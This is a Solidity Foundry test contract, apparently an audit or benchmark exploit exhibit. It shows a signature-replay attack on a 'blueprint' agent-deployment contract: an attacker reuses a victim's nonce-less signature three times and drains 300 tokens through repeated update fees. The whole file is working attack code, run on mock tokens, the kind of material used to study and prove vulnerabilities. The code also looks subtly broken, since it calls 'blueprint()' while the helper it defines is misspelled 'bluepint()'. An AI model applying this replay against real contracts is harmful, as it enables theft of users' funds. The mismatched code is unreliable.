// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L00b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        address worker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin setup: enable payment token and set costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim setup: mint and approve
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates agent with token (sets deploymentOwners[requestID] = victim)
        bytes32 pid = keccak256("project-replay");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        // Worker picks up the deployment request so status != Issued
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Victim signs an update config (digest has no nonce -> replayable)
        string memory newConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Sanity: attacker cannot call the direct (non-sig) path because it is not the owner
        vm.prank(attacker);
        (bool directOk,) = address(blueprint()).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), pid, requestID, newConfig
            )
        );
        assertFalse(directOk, "attacker should not be able to call direct path");

        // Measure exact victim balance before the replay attack
        uint256 balBefore = mockToken.balanceOf(victim);
        uint256 cost = blueprint.paymentOpCostMp(address(mockToken), "update_agent");
        assertEq(cost, 100e18, "unexpected update cost");

        // Attacker replays the same signature 3 times, each time charging the victim
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        vm.stopPrank();

        uint256 balAfter = mockToken.balanceOf(victim);

        // Exact delta: 3 replays * 100e18 = 300e18 drained from victim
        uint256 expectedDelta = 3 * cost;
        assertEq(balBefore - balAfter, expectedDelta, "victim loss does not match exact replay delta");
        assertEq(balAfter, balBefore - expectedDelta, "victim balance mismatch");
        _impact("victim_loss_amount", expectedDelta);
    }

    function bluepint() internal view returns (address) {
        return address(blueprint);
    }
}

